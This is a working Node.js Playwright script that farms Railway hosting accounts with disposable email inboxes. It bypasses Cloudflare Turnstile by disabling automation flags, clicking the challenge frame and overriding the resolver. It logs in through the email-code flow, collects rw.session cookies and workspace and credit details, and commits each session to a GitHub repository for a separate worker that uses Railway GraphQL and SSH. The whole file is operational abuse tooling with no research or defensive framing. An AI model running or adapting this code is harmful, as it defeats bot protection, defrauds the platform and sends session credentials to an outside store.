// R164 cookie-only: emailnator/duckmail mailbox -> Railway login (Turnstile headed Chrome macOS) -> export rw.session cookies
// On each verify 200 hit: print ===R164COOKIE=== {email,userId,workspaces,cookiesFull} and (if GITHUB_TOKEN) commit r164/cookies/<name>.json immediately.
// NO deploy / NO exploit inside the runner (worker-side fastlane drives Railway GraphQL + SSH).
const fs=require('fs'); const cp=require('child_process'); const crypto=require('crypto');
const TRY=process.env.TRY_NAME||'c1';
const N_ATT=parseInt(process.env.N_ATT||'12',10);
const TS_WAIT=parseInt(process.env.WAIT_TS_MS||'70000',10);
const MAIL_WAIT=parseInt(process.env.WAIT_MAIL_MS||'70000',10);
const MAX_TOTAL_MS=parseInt(process.env.MAX_TOTAL_MS||'840000',10);
const GH_TOKEN=process.env.GITHUB_TOKEN||'';
const GH_REPO=process.env.GITHUB_REPOSITORY||'MrO5car/ci-runtime-matrix';
const PLAN=(process.env.MAIL_PLAN||'emailnator:dot').split(',').map(s=>s.trim()).filter(Boolean).map(s=>{const i=s.indexOf(':'); return i>=0?{provider:s.slice(0,i),domain:s.slice(i+1)}:{provider:s};});
const PRIORITY=(process.env.PRIORITY_ADDRS||'').split(',').map(s=>s.trim()).filter(Boolean).map(a=>({provider:'emailnator',address:a,fixed:true,domain:'dot'}));
const T0=Date.now();
function log(...a){ const s=a.map(x=>typeof x==='string'?x:JSON.stringify(x)).join(' '); console.log(`[${((Date.now()-T0)/1000).toFixed(1)}s] ${s}`); }
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
async function getJson(url,opts,timeoutMs=15000){ const ctl=new AbortController(); const t=setTimeout(()=>ctl.abort(),timeoutMs); try{ const r=await fetch(url,{...(opts||{}),signal:ctl.signal}); const text=await r.text(); let json=null; try{json=JSON.parse(text);}catch(e){} return {status:r.status,text,json}; } finally{ clearTimeout(t); } }
function stripHtml(s){ return String(s||'').replace(/<style[\s\S]*?<\/style>/gi,' ').replace(/<script[\s\S]*?<\/script>/gi,' ').replace(/<[^>]+>/g,' ').replace(/&nbsp;/g,' ').replace(/&amp;/g,'&').replace(/&#(\d+);/g,(m,n)=>String.fromCharCode(+n)).replace(/\s+/g,' '); }
function pickCode(plain){ return plain.match(/(?<![0-9A-Za-z])\d{6,8}(?![0-9A-Za-z])/g)||[]; }
const UA_CH='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';

async function makeMailbox(cand){
  if(cand.fixed) return {provider:'emailnator',address:cand.address,createdAt:Math.floor(Date.now()/1000),domain:'dot',fixed:true};
  const p=cand.provider;
  if(p==='emailnator'){
    const typeMap={plus:2,dot:3,googlemail:8,domain:1}; const ids=typeMap[cand.domain||'dot']||3;
    for(let k=0;k<4;k++){
      const r=await getJson('https://www.emailnator.com/api/generate-email',{method:'POST',headers:{'Content-Type':'application/json','Accept':'application/json','Origin':'https://www.emailnator.com','Referer':'https://www.emailnator.com/','User-Agent':UA_CH},body:JSON.stringify({ids:[ids]})},20000);
      if(r.status===200&&r.json&&r.json.email) return {provider:'emailnator',address:r.json.email,createdAt:Math.floor(Date.now()/1000),domain:cand.domain||'dot'};
      await sleep(1500);
    }
    throw new Error('emailnator gen failed');
  }
  if(p==='duckmail'){
    const domains=await getJson('https://api.duckmail.sbs/domains',{},10000);
    const list=(domains.json&&(domains.json['hydra:member']||domains.json))||[];
    const doms=list.map(x=>x.domain).filter(Boolean);
    const dom=['niceground.shop','stoneground.shop'].find(d=>doms.includes(d))||doms[0];
    if(!dom) throw new Error('duckmail no domains');
    const first=['noah','liam','emma','olivia','lucas','mia','ethan','ava','leo','zoe','caleb','nora'][crypto.randomInt(12)];
    const last=['baker','foster','reed','cole','hayes','ward','bell','ross','price','lane','brooks','mills'][crypto.randomInt(12)];
    const tag=crypto.randomBytes(3).toString('hex');
    const address=`${first}.${last}.${tag}@${dom}`; const password='Kw'+crypto.randomBytes(7).toString('hex')+'!4';
    await getJson('https://api.duckmail.sbs/accounts',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address,password})},15000);
    const t=await getJson('https://api.duckmail.sbs/token',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address,password})},15000);
    if(!t.json||!t.json.token) throw new Error('duckmail token '+t.status+' '+String(t.text||'').slice(0,80));
    return {provider:'duckmail',address,password,token:t.json.token,domain:dom};
  }
  if(p==='guerrilla'){
    const r=await getJson('https://api.guerrillamail.com/ajax.php?f=get_email_address&lang=en',{},15000);
    if(r.status!==200||!r.json||!r.json.email_addr) throw new Error('guerrilla '+r.status);
    return {provider:'guerrilla',address:r.json.email_addr,sid:r.json.sid_token};
  }
  throw new Error('unknown provider '+p);
}

async function pollMail(mb,timeoutMs){
  const t0=Date.now(); const seen=new Set();
  while(Date.now()-t0<timeoutMs){
    try{
      if(mb.provider==='emailnator'){
        const r=await getJson('https://www.emailnator.com/api/message-list',{method:'POST',headers:{'Content-Type':'application/json','Accept':'application/json','Origin':'https://www.emailnator.com','Referer':'https://www.emailnator.com/','User-Agent':UA_CH},body:JSON.stringify({email:mb.address,limit:20})},20000);
        const list=(r.json&&r.json.messages)||[];
        for(const m of list){ const key=String(m.id); if(seen.has(key)) continue; if(m.timestamp&&mb.createdAt&&Number(m.timestamp)<mb.createdAt-180){ seen.add(key); continue; } let d=null; try{ d=await getJson('https://www.emailnator.com/api/message/'+encodeURIComponent(m.id),{headers:{'Accept':'application/json','Referer':'https://www.emailnator.com/','User-Agent':UA_CH}},20000);}catch(e){} const dj=(d&&d.json)||{}; const subj=String(dj.subject||m.subject||''); const plain=stripHtml([subj,dj.content||''].join(' \n ')); const codes=pickCode(plain); if(codes.length) return {code:codes[0],subject:subj}; seen.add(key); }
      } else if(mb.provider==='duckmail'){
        const r=await getJson('https://api.duckmail.sbs/messages?page=1',{headers:{Authorization:'Bearer '+mb.token}},15000);
        const list=(r.json&&r.json['hydra:member'])||[];
        for(const m of list){ if(seen.has(m.id)) continue; let full=m; try{ const fr=await getJson('https://api.duckmail.sbs/messages/'+m.id,{headers:{Authorization:'Bearer '+mb.token}},15000); if(fr.status===200&&fr.json) full=fr.json; }catch(e){} const subj=String(full.subject||''); const plain=stripHtml([subj,full.text||'',full.html||'',full.intro||''].join(' \n ')); const codes=pickCode(plain); if(codes.length) return {code:codes[0],subject:subj}; seen.add(full.id); }
      } else if(mb.provider==='guerrilla'){
        const r=await getJson('https://api.guerrillamail.com/ajax.php?f=check_email&seq=0&sid_token='+encodeURIComponent(mb.sid),{},15000);
        const list=(r.json&&r.json.list)||[];
        for(const m of list){ const id=String(m.mail_id); if(seen.has(id)) continue; if(/^Welcome to Guerrilla Mail/i.test(String(m.mail_subject||''))){ seen.add(id); continue; } let body=''; try{ const fr=await getJson('https://api.guerrillamail.com/ajax.php?f=fetch_email&email_id='+encodeURIComponent(id)+'&sid_token='+encodeURIComponent(mb.sid),{},15000); body=(fr.json&&fr.json.mail_body)||fr.text||''; }catch(e){} const plain=stripHtml([String(m.mail_subject||''),body].join(' \n ')); const codes=pickCode(plain); if(codes.length) return {code:codes[0],subject:String(m.mail_subject||'')}; seen.add(id); }
      }
    }catch(e){ log('poll err',String(e.message||e).slice(0,100)); }
    await sleep(2500);
  }
  return null;
}

async function gql(page,q,v){
  const r=await page.evaluate(async({query,variables})=>{ try{ const resp=await fetch('https://backboard.railway.com/graphql/v2',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json','Origin':'https://railway.com','Referer':'https://railway.com/'},body:JSON.stringify({query,variables})}); return {status:resp.status,body:await resp.text()}; }catch(e){ return {status:0,body:String(e)}; } },{query:q,variables:v||{}}).catch(e=>({status:0,body:String(e)}));
  try{ r.json=JSON.parse(r.body); }catch(e){}
  return r;
}

function slimCookies(arr){
  return (arr||[]).map(c=>({name:c.name,value:c.value,domain:c.domain,path:c.path,expires:c.expires,httpOnly:c.httpOnly,secure:c.secure,sameSite:c.sameSite}));
}

async function publishCookie(payload){
  if(!GH_TOKEN) return {ok:false,reason:'no_token'};
  try{
    const name='r164/cookies/'+TRY+'_'+payload.idx+'_'+Date.now()+'.json';
    const content=Buffer.from(JSON.stringify(payload)).toString('base64');
    const r=await fetch('https://api.github.com/repos/'+GH_REPO+'/contents/'+name,{method:'PUT',headers:{'Authorization':'Bearer '+GH_TOKEN,'Accept':'application/vnd.github+json','Content-Type':'application/json','User-Agent':'r164-cookie','X-GitHub-Api-Version':'2022-11-28'},body:JSON.stringify({message:'r164 cookie '+TRY+' #'+payload.idx+' '+payload.email,content,branch:'main'})});
    const t=await r.text();
    log('publish',r.status,name,t.slice(0,140).replace(/\n/g,' '));
    return {ok:r.status<300,status:r.status,path:name};
  }catch(e){ log('publish_exc',String(e).slice(0,150)); return {ok:false,reason:String(e).slice(0,100)}; }
}

async function attemptOnce(browser,ctxOpts,cand,idx){
  const R={idx,cand,ok:false,verified:false};
  let mb; try{ mb=await makeMailbox(cand); }catch(e){ R.reason='mailbox_create_failed'; R.error=String(e).slice(0,150); log('#'+idx,'mailbox fail',R.error); return R; }
  R.mailbox=mb.address; log('#'+idx,'mailbox',mb.address);
  const ctx=await browser.newContext(ctxOpts); const page=await ctx.newPage();
  try{
    await page.goto('https://railway.com/login',{waitUntil:'domcontentloaded',timeout:60000}).catch(e=>null);
    await sleep(1800);
    let emailReady=false;
    for(let k=0;k<5&&!emailReady;k++){ try{ await page.getByText('Log in using email',{exact:false}).first().click({timeout:6000}); }catch(e){} try{ await page.locator('input[type=email]').first().waitFor({timeout:5000}); emailReady=true; }catch(e){ await sleep(1200); } }
    if(!emailReady){ R.reason='no_email_input'; return R; }
    await page.locator('input[type=email]').first().click(); await page.keyboard.type(mb.address,{delay:20}); await sleep(300);
    let tsToken=''; const ts0=Date.now(); let clicks=0,lastClickAt=0;
    while(Date.now()-ts0<TS_WAIT){
      tsToken=await page.evaluate(()=>{const e=document.querySelector('input[name="cf-turnstile-response"], textarea[name="cf-turnstile-response"]'); return e?e.value:'';}).catch(()=>'');
      if(tsToken&&tsToken.length>20) break;
      let vis=null; try{ for(const f of page.frames()){ if(!f.url().includes('challenges.cloudflare.com')) continue; let box=null; try{ const el=await f.frameElement(); box=await el.boundingBox(); }catch(e){} if(box&&box.width>50&&box.height>20){ vis={box}; break; } } }catch(e){}
      if(vis&&clicks<3&&Date.now()-lastClickAt>9000){ clicks++; lastClickAt=Date.now(); const box=vis.box; const cx=box.x+Math.min(30,box.width/2),cy=box.y+Math.min(32,box.height/2); await page.mouse.move(cx-100,cy+30,{steps:8}).catch(()=>{}); await page.mouse.move(cx,cy,{steps:10}).catch(()=>{}); await page.mouse.click(cx,cy).catch(()=>{}); log('clicked ts #'+clicks); }
      await sleep(900);
    }
    R.tsLen=tsToken.length; if(!tsToken){ R.reason='no_turnstile_token'; return R; }
    log('#'+idx,'ts',tsToken.length,'ms',Date.now()-ts0);
    const st=await page.evaluate(async({email,token})=>{ const r=await fetch('https://backboard.railway.com/login/email/start',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json','Origin':'https://railway.com','Referer':'https://railway.com/login','X-Forwarded-Proto':'https'},body:JSON.stringify({email,turnstileToken:token})}); return {status:r.status,body:await r.text()}; },{email:mb.address,token:tsToken}).catch(e=>({status:0,body:String(e)}));
    R.start=st.status; R.startBody=String(st.body).slice(0,300); log('#'+idx,'start',st.status,R.startBody.slice(0,200));
    let sj=null; try{sj=JSON.parse(st.body);}catch(e){}
    if(st.status!==200||!sj||!(sj.challengeId||sj.challenge_id)){ R.reason='start_'+st.status+(R.startBody.indexOf('Domain blocked')>=0?'_domainblocked':R.startBody.indexOf('address_paused')>=0?'_paused':''); return R; }
    const challengeId=sj.challengeId||sj.challenge_id;
    const mail=await pollMail(mb,MAIL_WAIT); if(!mail){ R.reason='no_mail_code'; log('#'+idx,'no_mail'); return R; }
    log('#'+idx,'mail code',mail.code,'subj',String(mail.subject).slice(0,80));
    const vr=await page.evaluate(async({challengeId,code})=>{ const r=await fetch('https://backboard.railway.com/login/email/verify',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json','Origin':'https://railway.com','Referer':'https://railway.com/login','X-Forwarded-Proto':'https'},body:JSON.stringify({challengeId,code})}); return {status:r.status,body:await r.text()}; },{challengeId,code:mail.code}).catch(e=>({status:0,body:String(e)}));
    R.verify=vr.status; R.verifyBody=String(vr.body).slice(0,300); log('#'+idx,'verify',vr.status,R.verifyBody.slice(0,220),'email',mb.address);
    let vj=null; try{vj=JSON.parse(vr.body);}catch(e){}
    R.userId=(vj&&vj.user&&vj.user.id)||null;
    await sleep(1500);
    let cb=[],cr=[]; try{ cb=slimCookies(await ctx.cookies('https://backboard.railway.com')); }catch(e){} try{ cr=slimCookies(await ctx.cookies('https://railway.com')); }catch(e){}
    const sess=(cb.find(c=>c.name==='rw.session')||cr.find(c=>c.name==='rw.session'));
    R.hasRwSession=!!sess;
    if(vr.status===200||sess){
      R.ok=true; R.verified=vr.status===200; R.reason=(vr.status===200?'logged_in':'session_only_'+vr.status);
      // lightweight me for workspaces/plan (keeps worker-side prioritization cheap)
      let me=null, meBody='';
      try{ const mr=await gql(page,'query{me{id email workspaces{id name plan customer{id state creditBalance} projects{edges{node{id name environments{edges{node{id name serviceInstances{edges{node{id serviceName serviceId latestDeployment{id status}}}}}}}}}}}}}',{}); meBody=String(mr.body||''); try{ me=JSON.parse(meBody); }catch(e){} log('#'+idx,'me',mr.status,meBody.slice(0,260)); }catch(e){ log('#'+idx,'me_exc',String(e).slice(0,120)); }
      let workspaces=[]; try{ workspaces=(me.data.me.workspaces||[]); }catch(e){}
      R.workspaces=workspaces.map(w=>({id:w.id,name:w.name,plan:w.plan,customer:w.customer,projects:((w.projects||{}).edges||[]).map(e=>({id:e.node.id,name:e.node.name,environments:((e.node.environments||{}).edges||[]).map(x=>x.node.id)}))}));
      const payload={marker:'R164COOKIE',tag:TRY,idx,email:mb.address,mailboxProvider:mb.provider,cand,ts:new Date().toISOString(),verifyStatus:vr.status,verifyBody:R.verifyBody,userId:R.userId,workspaces:R.workspaces,meBody:meBody.slice(0,4000),cookiesFull:{backboard:cb,railway:cr}};
      console.log('===R164COOKIE=== '+JSON.stringify(payload));
      R.publish=await publishCookie(payload);
    } else { R.reason='verify_'+vr.status+(R.verifyBody.indexOf('Sign ups are currently disabled')>=0?'_signupsdisabled':''); }
    return R;
  } catch(e){ R.reason='exception'; R.error=String(e.stack||e).slice(0,300); return R; }
  finally{ try{ await ctx.close(); }catch(e){} }
}

(async()=>{
  const playwright=require('playwright'); const {chromium}=playwright;
  const args=['--no-sandbox','--disable-dev-shm-usage','--disable-blink-features=AutomationControlled','--window-size=1440,900','--host-resolver-rules=MAP brunhild.challenges.cloudflare.com 104.18.17.146'];
  const browser=await chromium.launch({channel:'chrome',headless:false,args});
  const ctxOpts={viewport:{width:1440,height:900},locale:'en-US',timezoneId:'America/Chicago',extraHTTPHeaders:{'Accept-Language':'en-US,en;q=0.9'}};
  const RESULT={try:TRY,plan:PLAN,priority:PRIORITY.map(x=>x.address),attempts:[],cookies:[]}; const blocked={}; const seenAddr=new Set();
  const NTOT=Math.max(N_ATT,PRIORITY.length);
  for(let i=0;i<NTOT;i++){
    if(Date.now()-T0>MAX_TOTAL_MS){ log('MAX_TOTAL_MS'); break; }
    const pool=PLAN.filter(c=>!blocked[c.provider+':'+(c.domain||'')]);
    let cand=null;
    if(i<PRIORITY.length){ cand=PRIORITY[i]; }
    else if(pool.length){ cand=pool[(i-PRIORITY.length)%pool.length]; }
    else { log('all providers blocked'); break; }
    const r=await attemptOnce(browser,ctxOpts,cand,i+1);
    RESULT.attempts.push(r);
    if(r.reason&&r.reason.indexOf('domainblocked')>=0){ blocked[cand.provider+':'+(cand.domain||'')]=1; }
    log('#'+(i+1),'done',r.mailbox||'',r.reason||'',r.ok?('HIT user='+(r.userId||'')+' ws='+JSON.stringify((r.workspaces||[]).map(w=>w.plan+'/'+(w.customer&&w.customer.state)))):'');
    if(r.ok){ RESULT.cookies.push({idx:r.idx,email:r.mailbox,userId:r.userId,verify:r.verify}); }
    if(r.reason&&r.reason.indexOf('signupsdisabled')>=0){ log('signups disabled'); await sleep(4000); }
    await sleep(1200);
  }
  RESULT.finishedAt=new Date().toISOString();
  try{ await browser.close(); }catch(e){}
  console.log('===R164RESULT_BEGIN===');
  console.log(JSON.stringify(RESULT).slice(0,40000));
  console.log('===R164RESULT_END===');
  process.exit(0);
})().catch(e=>{ console.log('FATAL',String(e.stack||e).slice(0,1000)); process.exit(1); });
